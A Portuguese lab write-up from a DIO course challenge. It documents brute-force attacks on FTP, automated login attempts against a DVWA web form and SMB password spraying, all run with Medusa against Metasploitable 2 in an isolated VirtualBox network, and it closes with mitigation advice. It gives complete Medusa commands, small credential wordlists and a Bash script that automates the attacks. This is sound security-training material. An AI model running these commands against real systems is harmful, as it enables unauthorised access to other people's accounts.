# Laboratório de Simulação de Ataques de Autenticação e Mitigação com Medusa - D.I.O

## Descrição do Desafio

Implementar, documentar e compartilhar um projeto prático utilizando Kali Linux e a ferramenta Medusa, em conjunto com ambientes vulneráveis (por exemplo, Metasploitable 2 e DVWA), para simular cenários de ataque de força bruta e exercitar medidas de prevenção.

-	Configurar o ambiente: duas VMs (Kali Linux e Metasploitable 2) no VirtualBox, com rede interna (host-only).
-	Executar ataques simulados: força bruta em FTP, automação de tentativas em formulário web (DVWA) e password spraying em SMB com enumeração de usuários.
-	Documentar os testes: wordlists simples, comandos utilizados, validação de acessos e recomendações de mitigação.

### Documentações e ferramentas Oficiais

-	[Kali Linux – Site Oficial](https://www.kali.org/)
-	[DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
-	[Medusa – Documentação](https://manpages.ubuntu.com/manpages/focal/man1/medusa.1.html)
-	[Nmap – Manual Oficial](https://nmap.org/book/)
-	[VirtualBox](https://www.virtualbox.org/)


> **Aviso de Escopo e Ética:** Todos os testes descritos neste projeto foram executados exclusivamente em ambiente virtualizado isolado (rede *Host-Only*), sem conexão com redes externas ou sistemas de terceiros, para fins educacionais e de defesa cibernética.


***Este projeto documenta meu laboratório prático de segurança ofensiva e defensiva. O objetivo aqui foi sair da teoria e entender, na prática, como ferramentas automatizadas exploram credenciais fracas em serviços comuns e, principalmente, como configurar barreiras reais para impedir isso. Para manter tudo seguro e controlado, foi montado uma rede isolada no VirtualBox conectando uma máquina Kali Linux a um ambiente vulnerável (Metasploitable 2 e DVWA).***

---

## 1. Visão Geral e Arquitetura do Laboratório


- Topologia de Rede (VirtualBox — Host-Only)

| Máquina / Aplicação | Papel | IP Exemplo | Serviços / Alvos |
| :--- | :--- | :--- | :--- |
| **Kali Linux** | Origem da simulação / auditoria | `192.168.56.10` | `nmap`, `medusa`, scripts auxiliares |
| **Metasploitable 2** | Alvo vulnerável (serviços de rede) | `192.168.56.20` | FTP (`21`), SMB (`445`), aplicação web (`80`) |
| **DVWA** | Alvo web didático | `192.168.56.20/dvwa/` | Formulário de login (`/dvwa/login.php`) |

---

## 2. Estudos e Conceitos Fundamentais

- Antes da execução prática, revise os fundamentos que diferenciam os cenários testados:

* **Força bruta clássica (FTP):** testa combinações de usuários e senhas diretamente contra o serviço. Em protocolos sem proteção contra repetição ou sem bloqueio de taxa, gera alto volume de tentativas em curto intervalo.
* **Automação em formulários web (DVWA):** exige lidar com parâmetros HTTP (`POST`), identificadores de sessão (`PHPSESSID`), nível de segurança da aplicação e critérios de detecção de falha ou sucesso na resposta HTML.
* **Password spraying (SMB):** em vez de testar várias senhas para um único usuário (o que dispara bloqueios rápidos ou ruído concentrado), testa poucas senhas comuns em vários usuários. Reduz o risco de bloqueio imediato de contas, mas depende de senhas fracas ou reutilizadas.
* **Mitigação e defesa:** combina controles preventivos (senhas fortes, MFA), detectivos (logs, alertas de falha repetida) e corretivos/restritivos (*rate limiting*, *backoff*, desativação de protocolos inseguros).

---

### 3. Preparação de Wordlists de Laboratório

- Para manter os testes rápidos e previsíveis no ambiente local, foram criadas listas reduzidas de usuários e senhas:

```

mkdir -p ~/lab-medusa/wordlists

cat << 'EOF' > ~/lab-medusa/wordlists/users.txt
admin
msfadmin
user
ftp
guest
EOF

cat << 'EOF' > ~/lab-medusa/wordlists/passwords.txt
123456
password
admin
msfadmin
qwerty
EOF

```

---

### 4. Verificação Prévia de Conectividade e Portas

- É  importante para garantir que o alvo está acessível na rede e que os serviços esperados estão ativos antes de iniciar os testes.

```
ping -c 2 192.168.56.20
nmap -sV -p 21,80,445 192.168.56.20
```

### 5. Execução dos Cenários com Medusa

- 1º Cenário: Força Bruta em FTP


```

medusa -h 192.168.56.20 \
  -U ~/lab-medusa/wordlists/users.txt \
  -P ~/lab-medusa/wordlists/passwords.txt \
  -M ftp -t 4 -f

```

- 2º Cenário: Tentativas Automatizadas em Formulário Web (DVWA)

```

medusa -h 192.168.56.20 \
  -u admin \
  -P ~/lab-medusa/wordlists/passwords.txt \
  -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY:"Login failed" \
  -m COOKIE:"PHPSESSID=SUBSTITUA_AQUI; security=low" \
  -t 2

```

- 3º Cenário: Password Spraying em SMB

-- Bash -- 

```

medusa -h 192.168.56.20 \
  -U ~/lab-medusa/wordlists/users.txt \
  -p msfadmin \
  -M smbnt -t 2

```

### 6. Script Auxiliar para Padronizar Execução e Registrar Saída

- Foi desenvolvido um pequeno script em Bash para evitar erros de digitação e salvar um log timestamp de cada rodada no laboratório:

--- Bash ---

``` 

#!/usr/bin/env bash
set -euo pipefail

TARGET_IP="${1:-192.168.56.20}"
USER_LIST="${2:-$HOME/lab-medusa/wordlists/users.txt}"
PASS_LIST="${3:-$HOME/lab-medusa/wordlists/passwords.txt}"
LOG_DIR="$HOME/lab-medusa/logs"
TIMESTAMP="$(date +%Y%m%d-%H%M%S)"

mkdir -p "$LOG_DIR"

echo "[*] Iniciando simulação FTP contra $TARGET_IP..."
medusa -h "$TARGET_IP" -U "$USER_LIST" -P "$PASS_LIST" \
  -M ftp -t 4 -f | tee "$LOG_DIR/ftp-$TIMESTAMP.log"

echo "[*] Iniciando password spraying SMB (senha: msfadmin) contra $TARGET_IP..."
medusa -h "$TARGET_IP" -U "$USER_LIST" -p "msfadmin" \
  -M smbnt -t 2 | tee "$LOG_DIR/smb-$TIMESTAMP.log"

echo "[+] Logs salvos em $LOG_DIR"

```

## Resultados e Reflexões

    O que funcionou bem: manter -t (threads) baixo no laboratório evitou sobrecarga desnecessária na VM alvo e facilitou a leitura dos resultados.

    Dificuldades encontradas: em aplicações web como o DVWA, a sessão (PHPSESSID) ou a mudança de nível de segurança altera o comportamento da resposta; validar manualmente uma tentativa antes de automatizar economizou tempo de depuração.

    Reflexão sobre defesa: uma senha fraca ou padrão expõe o sistema mesmo que a rede esteja isolada. Além disso, bloqueios rígidos por IP ou conta sem critério podem gerar negação de serviço em ambientes reais, exigindo equilíbrio entre rate limiting, MFA e monitoramento de logs.

## Recomendações de Mitigação

    Autenticação forte e MFA: eliminar credenciais padrão, exigir senhas robustas e adotar autenticação multifator.

    Controle de taxa e detecção: aplicar rate limiting, CAPTCHA/proteção anti-automação em formulários web e monitorar picos de falha de autenticação.

    Redução de superfície: desativar serviços legados ou sem criptografia (como FTP simples), restringir acessos por firewall e manter sistemas atualizados.

## Conclusão

- Este laboratório reforçou na prática como credenciais fracas e serviços mal configurados expõem sistemas a ataques automatizados, e como medidas simples — como controle de taxa, autenticação multifator e boas políticas de senha — fazem diferença real na defesa. 

- Agradeço à **DIO (Digital Innovation One)** pela proposta deste desafio prático, que permitiu consolidar o conteúdo teórico em um ambiente controlado e estruturar este material como parte do meu portfólio de estudos em segurança da informação.

